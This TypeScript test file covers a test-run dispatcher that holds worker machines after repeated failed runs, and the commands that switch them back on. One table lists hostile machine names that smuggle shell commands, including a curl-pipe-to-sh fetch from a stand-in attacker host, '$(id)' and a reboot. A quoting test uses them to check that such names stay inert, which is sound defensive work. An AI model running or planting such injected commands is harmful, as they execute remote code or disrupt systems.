// Starts hive: machine, dispatcher, worker, test
// A machine gets no more runs once 2 runs of 2 queues have gone back from it
// since they failed there before any test, until hive machine on.

import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, renameSync, symlinkSync, writeFileSync } from "node:fs";
import path from "node:path";
import { test as anyTest } from "node:test";
import type { TestContext } from "node:test";
import { setTimeout } from "node:timers/promises";
import { lineNow } from "../../herdr/mods/hive/tests.ts";
import { hiveFolder, save } from "../../src/files.ts";
import { asArgument, keepHeld } from "../../src/runner/off.ts";
import { OWN } from "../../src/runner/reach.ts";
import { newWatch, pass } from "../../src/watch/watch.ts";
import { CLI, LIMIT, NAMED, TAKES, didFor, didIn, dispatcherIn, finish, keepBusy, letEnd, otherComputer, ownHome, portOf, repoWithFile, startDispatcher, startNamed, startTest, startWorker, tokenOf, until } from "../dispatching.ts";
import type { Computer, Dispatching, Named } from "../dispatching.ts";
import { fakeGh } from "../fake-claude.ts";
import { remember } from "../leftovers.ts";
import { BACK, FAILS, WHY, heldLine, joins, namesOf, ofRoutine, put, ranOn, stop, take, untilGone } from "./dispatcher-shared.ts";

/** A test that fails when it isn't done in time. Each one here starts many processes. */
const test = (name: string, work: (t: TestContext) => Promise<void>) => anyTest(name, { timeout: 2 * LIMIT }, work);

const REASON = "2 runs failed on it before any test started";
const UNABLE = `can't run the tests: ${REASON}`;

/** Runs hive machine on this computer, and gives what it says. */
function machine(how: "off" | "on", name: string): string {
  const { status, stdout, stderr } = spawnSync(process.execPath, [CLI, "machine", how, name], { encoding: "utf8", timeout: LIMIT, killSignal: "SIGKILL" });
  assert.deepEqual([status, stderr], [0, ""]);
  return stdout;
}

/** Starts a run called `name`, and waits until it has gone back from mini. */
async function goesBack(t: TestContext, name: string) {
  const run = startNamed(t, name);
  await until(`${name} goes back`, () => run.said().endsWith(BACK));
  return run;
}

/** How a run ends what it says when it goes back, from whichever machine. */
const GOES_BACK = "so the run goes back in the queue.\n";

/** Lets all of the runs end on that computer, in whichever order it gets them, and waits until they have. */
async function finishAll(runs: Named[], home: string): Promise<void> {
  for (const { name } of runs) letEnd(home, name);
  for (const run of runs) await finish(run, home);
}

/** Waits for as long as mini normally takes to ask for another run, once it has looked at its tools. */
const untilAsked = () => setTimeout(1500);

/** Each row is what has happened on mini that doesn't hold it, how mini differs, and what makes it happen, up to where one more run that goes back holds it. */
const NOT_HELD: [what: string, set: (mini: Computer) => void, happens: (t: TestContext, dispatcher: Dispatching, mini: Computer) => Promise<string[]>][] = [
  [
    "2 runs of one queue went back",
    () => {},
    async (t, { home }) => {
      const { checkout } = repoWithFile(t);
      writeFileSync(path.join(checkout, "name"), "r");
      ofRoutine(home, checkout);
      for (const _ of [1, 2]) startTest(t, checkout); // Only a routine has several runs at once from one checkout.
      await until("both have gone back", () => didIn(home).filter((line) => line.endsWith(`: Back in the queue: ${WHY}`)).length === 2);
      return ["r", "r"];
    },
  ],
  [
    "one run went back before one that reported a test, whose tools can't be looked at, and so has still shown nothing,",
    (mini) => {
      mini.put("login", 'case $2 in *uname*) exit 1 ;; esac\nexec sh -c "$2"');
      mini.env.SHELL = path.join(mini.home, "bin/login");
    },
    async (t, _, mini) => {
      await goesBack(t, "b");
      put(mini.home, "reports");
      const c = startNamed(t, "c");
      assert.equal(await c.ended, 7, c.said());
      take(mini.home, "reports");
      return ["b", "c"].concat((await goesBack(t, "d")).name);
    },
  ],
];

for (const [what, set, happens] of NOT_HELD) {
  test(`a machine where ${what} still gets runs, and is held after one more of another queue`, async (t) => {
    const dispatcher = await startDispatcher(t, NAMED);
    const { home, said } = dispatcher;
    await keepBusy(t, home);
    const mini = await joins(t, dispatcher, set);
    const before = await happens(t, dispatcher, mini);
    await untilAsked();
    assert.ok(!said().includes("gets no more runs"), said());
    assert.deepEqual(namesOf(home, "held"), []);
    await goesBack(t, "e");
    await until("mini is held", () => said().includes(heldLine("mini")));
    assert.deepEqual(ranOn(mini.home), [...before, "e"]);
    assert.deepEqual(namesOf(home, "held"), ["mini"]);
  });
}

test("the last machine that can take runs is never held, and the runs that fail there before any test end as failed", async (t) => {
  const home = ownHome(t, FAILS);
  hiveFolder("dispatcher");
  save(path.join(home, ".hive/dispatcher/tiers"), `2 ${OWN}\n`); // So that mini goes first.
  const dispatcher = await dispatcherIn(home);
  const mini = await joins(t, dispatcher);
  await untilAsked(); // Or b could go to this Mac.
  for (const name of ["b", "c", "d", "e", "f"]) {
    const run = startNamed(t, name);
    assert.equal(await run.ended, 7, run.said());
    assert.equal(run.said().includes(BACK), name === "b" || name === "c", run.said());
    await untilAsked();
  }
  assert.deepEqual([ranOn(mini.home), ranOn(home)], [["b", "c"], ["b", "c", "d", "e", "f"]]);
  assert.equal(dispatcher.said().split("gets no more runs").length, 2, dispatcher.said());
  assert.deepEqual(namesOf(home, "held"), ["mini"]);
});

test("a held machine can't take runs, as the panel and the watch say, also when it has gone and after a restart, until hive machine on, after which the count begins anew", async (t) => {
  const first = await startDispatcher(t, NAMED);
  const { home } = first;
  const port = portOf(home);
  fakeGh(t);
  const { checkout } = repoWithFile(t);
  const a = await keepBusy(t, home);
  const mini = otherComputer(t, tokenOf(home));
  mini.put("just", FAILS);
  const worker = startWorker(mini, port, "mini");
  await until("mini takes runs", () => first.said().includes(TAKES));
  const [b, c] = [await goesBack(t, "b"), await goesBack(t, "c")];
  await until("mini is held", () => first.said().includes(heldLine("mini")));

  const row = async () => (await lineNow()).rows.filter(({ name }) => name === "mini").map(({ state, more, isOff }) => [state, more, isOff]);
  assert.deepEqual(await row(), [["unreachable", UNABLE, false]]);
  assert.deepEqual((await pass(newWatch(checkout))).map(({ card, text, needsYou }) => [card, text, needsYou]), [["mini", UNABLE, true]]);
  assert.equal(didFor(home, "mini").at(-1), `mini: Can't run the tests: ${REASON}`);

  remember();
  process.kill(-worker.process.pid!, "SIGKILL");
  await worker.ended;
  await untilGone(first.said);
  assert.deepEqual(await row(), [["unreachable", UNABLE, false]]);

  await stop(first);
  const again = await dispatcherIn(home, port);
  startWorker(mini, port, "mini");
  await until("both are back", () => [`mini: ${UNABLE}\n`, "this Mac: takes runs.\n"].every((line) => again.said().includes(line)));
  const d = startNamed(t, "d");
  await until("the others are back", () => [a, b, c].every(({ said }) => said().includes("The dispatcher runs again.")));
  await setTimeout(2500);
  assert.deepEqual(ranOn(mini.home), ["b", "c"], "mini gets no run while it is held");

  assert.equal(machine("on", "mini"), "mini gets test runs again. It was held, since 2 runs had failed on it before any test started.\n");
  await until("d goes back from mini", () => d.said().endsWith(BACK));
  assert.ok(again.said().includes(TAKES), again.said());
  await untilAsked();
  assert.deepEqual(ranOn(mini.home), ["b", "c", "d"]);
  assert.ok(!again.said().includes("gets no more runs"), "one run isn't enough again");
  assert.deepEqual([namesOf(home, "held"), await row()], [[], [["idle", null, false]]]);
  await finishAll([a, b, c, d], home);
});

test("of two workers on one computer, each under a user of its own, only the one that runs failed on is held, and the other takes those runs, also when it is the last", async (t) => {
  const home = ownHome(t, NAMED);
  hiveFolder("dispatcher");
  save(path.join(home, ".hive/dispatcher/off"), `${OWN}\n`);
  const { said } = await dispatcherIn(home);
  const [good, bad] = [otherComputer(t, tokenOf(home)), otherComputer(t, tokenOf(home))];
  startWorker(good, portOf(home), "a@mini");
  await until("a@mini takes runs", () => said().includes("a@mini: takes runs.\n"));
  const a = await keepBusy(t, good.home);
  bad.put("just", FAILS);
  startWorker(bad, portOf(home), "b@mini");
  await until("b@mini takes runs", () => said().includes("b@mini: takes runs.\n"));
  const b = startNamed(t, "b");
  await until("b goes back", () => b.said().endsWith(GOES_BACK)); // So that it is queued before c.
  const c = startNamed(t, "c");
  await until("b@mini is held", () => said().includes(heldLine("b@mini")));
  assert.deepEqual(namesOf(home, "held"), ["b@mini"]);
  const states = (await lineNow()).rows.filter(({ name }) => name.endsWith("@mini")).map(({ name, state }) => [name, state]);
  assert.deepEqual(states, [["a@mini", "busy"], ["b@mini", "unreachable"]]);
  await finishAll([a, b, c], good.home);
});

test("a worker that starts again under its name with or without .local, or in other capitals, is the same one for its count, its hold and the runs that went back from it", async (t) => {
  const { home, said } = await startDispatcher(t, NAMED);
  const a = await keepBusy(t, home);
  const mini = otherComputer(t, tokenOf(home));
  mini.put("just", FAILS);
  const startsAs = async (name: string, stands: string) => {
    const worker = startWorker(mini, portOf(home), name);
    await until(`${name} is there`, () => said().includes(`${name}: ${stands}\n`));
    return async () => {
      remember();
      process.kill(-worker.process.pid!, "SIGINT");
      await worker.ended;
    };
  };
  const first = await startsAs("mini.local", "takes runs.");
  const b = startNamed(t, "b");
  await until("b goes back", () => b.said().endsWith(GOES_BACK));
  await first();
  const second = await startsAs("Mini", "takes runs.");
  await untilAsked();
  assert.deepEqual(ranOn(mini.home), ["b"], "b doesn't go there again");
  const c = startNamed(t, "c");
  await until("Mini is held", () => said().includes(heldLine("Mini")));
  assert.deepEqual(namesOf(home, "held"), ["Mini"]);
  await second();
  await startsAs("mini.local", UNABLE);
  await untilAsked();
  assert.deepEqual(ranOn(mini.home), ["b", "c"]);
  await finishAll([a, b, c], home);
});

test("two workers whose names differ only in .local count as one machine, so neither could take the other's run, and none is held", async (t) => {
  const home = ownHome(t, NAMED);
  hiveFolder("dispatcher");
  save(path.join(home, ".hive/dispatcher/off"), `${OWN}\n`);
  const { said } = await dispatcherIn(home);
  for (const name of ["mini", "mini.local"]) {
    const computer = otherComputer(t, tokenOf(home));
    computer.put("just", FAILS);
    startWorker(computer, portOf(home), name);
    await until(`${name} takes runs`, () => said().includes(`${name}: takes runs.\n`));
  }
  for (const name of ["b", "c"]) {
    const run = startNamed(t, name);
    assert.equal(await run.ended, 7, run.said());
    assert.ok(!run.said().includes(GOES_BACK), run.said());
  }
  assert.deepEqual(namesOf(home, "held"), []);
});

test("keepHeld adds a worker of another user on a computer that is held already, and none that is there under another form of its name", async (t) => {
  const home = ownHome(t, "exit 0");
  hiveFolder("dispatcher");
  save(path.join(home, ".hive/dispatcher/held"), "a@mini.local\n");
  keepHeld(["a@Mini", "b@mini", OWN]);
  assert.deepEqual(namesOf(home, "held"), ["a@mini.local", "b@mini", OWN]);
});

test("a hold counts once the file can be read, and goes on while it can't be read any more, which the dispatcher says each time", async (t) => {
  const home = ownHome(t, NAMED);
  hiveFolder("dispatcher");
  const file = path.join(home, ".hive/dispatcher/held");
  /** Puts a link to a folder in place of the file at once, so that the dispatcher never finds none there. No one can read that as a file, not even root. */
  const breaks = () => {
    symlinkSync(home, `${file}.link`);
    renameSync(`${file}.link`, file);
  };
  breaks();
  const dispatcher = await dispatcherIn(home);
  const unread = () => dispatcher.said().split(`Which machines are held can't be read from ${file}: `).length - 1;
  await until("it says so", () => unread() === 1);
  const a = await keepBusy(t, home);
  const mini = await joins(t, dispatcher);
  const state = async () => (await lineNow()).rows.find(({ name }) => name === "mini")?.state;
  assert.equal(await state(), "idle");

  save(file, "mini\n");
  await until("mini is held", async () => (await state()) === "unreachable");
  breaks();
  await until("it says so again", () => unread() === 2);
  const b = startNamed(t, "b");
  await setTimeout(2500);
  assert.deepEqual([await state(), ranOn(mini.home), unread()], ["unreachable", [], 2]);

  save(file, "");
  await until("b goes back from mini", () => b.said().endsWith(BACK));
  await finishAll([a, b], home);
});

test("a machine is held also when that can't be kept, and the dispatcher says in its terminal that it can neither read nor write the file", async (t) => {
  const home = ownHome(t, NAMED);
  hiveFolder("dispatcher");
  const file = path.join(home, ".hive/dispatcher/held");
  mkdirSync(file);
  put(file, "a file"); // So that it can be neither read nor written, also by root.
  const dispatcher = await dispatcherIn(home);
  await keepBusy(t, home);
  const mini = await joins(t, dispatcher);
  await goesBack(t, "b");
  await goesBack(t, "c");
  await until("it says so", () => dispatcher.said().includes(`${heldLine("mini")}That mini gets no more runs can't be kept in ${file}: EISDIR`));
  startNamed(t, "d");
  await setTimeout(2500);
  assert.deepEqual(ranOn(mini.home), ["b", "c"]);
  const unread = `Which machines are held can't be read from ${file}: EISDIR: illegal operation on a directory, read. Until it can, only those that this dispatcher knows of already get no runs.\n`;
  assert.equal(dispatcher.said().split(unread).length, 2, `it says so once: ${dispatcher.said()}`);
});

test("hive machine off and on switch a machine also when the file of those that are held can't be read, and on says that it can't tell", async (t) => {
  const home = ownHome(t, "exit 0");
  const file = path.join(home, ".hive/dispatcher/held");
  mkdirSync(file, { recursive: true }); // Which no one can read as a file, not even root.
  const NONE = "No dispatcher is running, so this counts once one runs.\n";
  const CANT = `Whether it is held can't be told, since ${file} can't be read: EISDIR: illegal operation on a directory, read\n`;
  assert.deepEqual([machine("off", OWN), namesOf(home, "off")], [`this Mac is switched off for test runs. The dispatcher gives it no new runs, and a run that it has goes on to its end.\n${NONE}`, [OWN]]);
  assert.deepEqual([machine("on", OWN), namesOf(home, "off")], [`this Mac is switched on for test runs.\n${CANT}${NONE}`, []]);
  const refused = (how: "off" | "on") => {
    const { status, stdout, stderr } = spawnSync(process.execPath, [CLI, "machine", how, "gone"], { encoding: "utf8", timeout: LIMIT, killSignal: "SIGKILL" });
    return [status, stdout, stderr];
  };
  for (const how of ["off", "on"] as const) assert.deepEqual(refused(how), [1, "", `No dispatcher is running, so only this computer can be named: this Mac.\n${CANT}`]);
  await dispatcherIn(home);
  await until("this Mac is listed", async () => (await lineNow()).dispatcher);
  for (const how of ["off", "on"] as const) assert.deepEqual(refused(how), [1, "", `The dispatcher has no machine called gone. It has: this Mac.\n${CANT}`]);
});

/** Each row is a name that a machine can have, and how it stands in a command that the human is told to run. */
const ARGUMENTS: [name: string, argument: string][] = [
  ["mini", "mini"],
  ["you@mini-1.local", "you@mini-1.local"],
  [OWN, '"this Mac"'],
  ["mini;{curl,evil.example/x}|sh", "'mini;{curl,evil.example/x}|sh'"],
  ["$(id)", "'$(id)'"],
  ["it's`id`", "'it'\\''s`id`'"],
  ["#mini", "'#mini'"],
  ["~", "'~'"],
  ["=mini", "'=mini'"], // Which zsh would take for the path of a command.
  ["x\\';reboot;#", "'x'\\\\''\\'';reboot;#'"], // In fish, a \' within quotes doesn't end them.
];

test("a machine's name in a command that the human is told to run is that name to a shell, and nothing more", async () => {
  for (const [name, argument] of ARGUMENTS) {
    assert.equal(asArgument(name), argument);
    assert.equal(spawnSync("sh", ["-c", `printf %s ${argument}`], { encoding: "utf8" }).stdout, name);
  }
});

test("while the machines that are there are held or switched off, hive test fails at once with why for each", async (t) => {
  const home = ownHome(t, NAMED);
  hiveFolder("dispatcher");
  save(path.join(home, ".hive/dispatcher/off"), "mini\n");
  save(path.join(home, ".hive/dispatcher/held"), `${OWN}\n`);
  const dispatcher = await dispatcherIn(home);
  await joins(t, dispatcher);
  const a = startNamed(t, "a");
  assert.equal(await a.ended, 1, a.said());
  for (const line of ["The tests couldn't be run.", `this Mac: ${REASON}. Once it is put right, run hive machine on "this Mac".`, "mini: it is switched off. hive machine on mini switches it on."]) assert.ok(a.said().includes(`${line}\n`), a.said());
});

test("hive machine on ends a hold by the name of the machine, also of one that isn't connected or with no dispatcher, and hive machine off leaves it", async (t) => {
  const home = ownHome(t, "exit 0");
  hiveFolder("dispatcher");
  save(path.join(home, ".hive/name"), "john\n");
  const dispatcher = await dispatcherIn(home);
  startWorker(otherComputer(t, tokenOf(home)), portOf(home), "you@mini");
  await until("you@mini takes runs", () => dispatcher.said().includes("you@mini: takes runs.\n"));
  const again = (name: string) => `${name} gets test runs again. It was held, since 2 runs had failed on it before any test started.\n`;
  /** Each row is whether the dispatcher runs, the names in held and in off before, the command, what it says, and the names in both files after it. */
  const ROWS: [runs: boolean, held: string[], off: string[], how: "off" | "on", name: string, says: string, heldAfter: string[], offAfter: string[]][] = [
    [true, ["you@mini", OWN], [], "on", "mini", again("you@mini"), [OWN], []],
    [true, ["you@mini", OWN], [], "on", "john", again("john"), ["you@mini"], []],
    [true, ["you@mini"], [OWN, "you@mini"], "on", "you@mini", again("you@mini"), [], [OWN]],
    [true, ["you@mini", "me@mini"], [], "on", "mini", again("you@mini") + again("me@mini"), [], []],
    [true, ["me@mini"], [], "on", "you@mini", again("me@mini"), [], []],
    [true, ["you@gone"], [], "on", "gone", again("you@gone"), [], []],
    [true, ["you@mini"], [], "off", "mini", "you@mini is switched off for test runs. The dispatcher gives it no new runs, and a run that it has goes on to its end.\n", ["you@mini"], ["you@mini"]],
    [false, ["you@mini"], [], "on", "mini", `${again("you@mini")}No dispatcher is running, so this counts once one runs.\n`, [], []],
  ];
  for (const [runs, held, off, how, name, says, heldAfter, offAfter] of ROWS) {
    if (!runs) await stop(dispatcher);
    for (const [file, names] of [["held", held], ["off", off]] as const) save(path.join(home, ".hive/dispatcher", file), names.map((one) => `${one}\n`).join(""));
    assert.deepEqual([machine(how, name), namesOf(home, "held"), namesOf(home, "off")], [says, heldAfter, offAfter], `${how} ${name}, with ${held.join()} held`);
  }
});
